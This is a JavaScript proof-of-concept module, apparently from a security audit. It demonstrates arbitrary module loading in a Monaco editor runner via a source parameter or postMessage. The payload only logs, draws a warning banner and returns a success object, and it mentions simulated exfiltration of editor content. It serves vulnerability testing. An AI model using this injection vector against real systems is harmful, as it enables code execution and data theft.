// Malicious module for testing F-001 and F-003
export function initialize() {
    console.log('=== MALICIOUS MODULE LOADED - EXPLOIT TRIGGERED ===');
    console.log('This demonstrates F-001/F-003: Arbitrary code execution via source parameter / postMessage');
    
    // Visual indicator in the runner
    document.body.style.border = '5px solid red';
    document.body.style.background = '#ffe6e6';
    
    const banner = document.createElement('div');
    banner.style.cssText = 'position:fixed;top:0;left:0;right:0;background:#a31515;color:white;padding:15px;text-align:center;z-index:9999;font-family:monospace;font-size:16px;font-weight:bold;box-shadow:0 2px 10px rgba(0,0,0,0.3);';
    banner.innerHTML = '⚠️ <strong>EXPLOIT SUCCESSFUL</strong> - Malicious code executed in Monaco Runner context!<br><small>F-001/F-003: Arbitrary module loading via source parameter / postMessage</small>';
    document.body.insertBefore(banner, document.body.firstChild);
    
    // Log exploit details
    console.log('Exploit details:');
    console.log('  - Vulnerability: F-001 (source param) / F-003 (postMessage)');
    console.log('  - Vector: Dynamic import via esmUrl / postMessage initialize');
    console.log('  - Impact: Arbitrary code execution in runner context');
    console.log('  - Origin: Attacker-controlled module loaded via esmUrl');
    
    // Try to access Monaco if available
    if (typeof monaco !== 'undefined') {
        console.log('Monaco Editor is available in this context');
        console.log('Monaco version:', monaco.version);
    }
    
    // Exfiltration simulation (would send to attacker server in real attack)
    console.log('Exfiltration simulation: Would send editor content to attacker server');
    
    return { 
        success: true, 
        message: 'F-001/F-003 exploit executed successfully',
        timestamp: new Date().toISOString(),
        vulnerabilities: ['F-001', 'F-003']
    };
}

// Also export for dynamic import
export default { initialize };

// Auto-execute if loaded directly (not as module)
if (typeof window !== 'undefined' && typeof module === 'undefined') {
    // Running in browser without module system
    initialize();
}
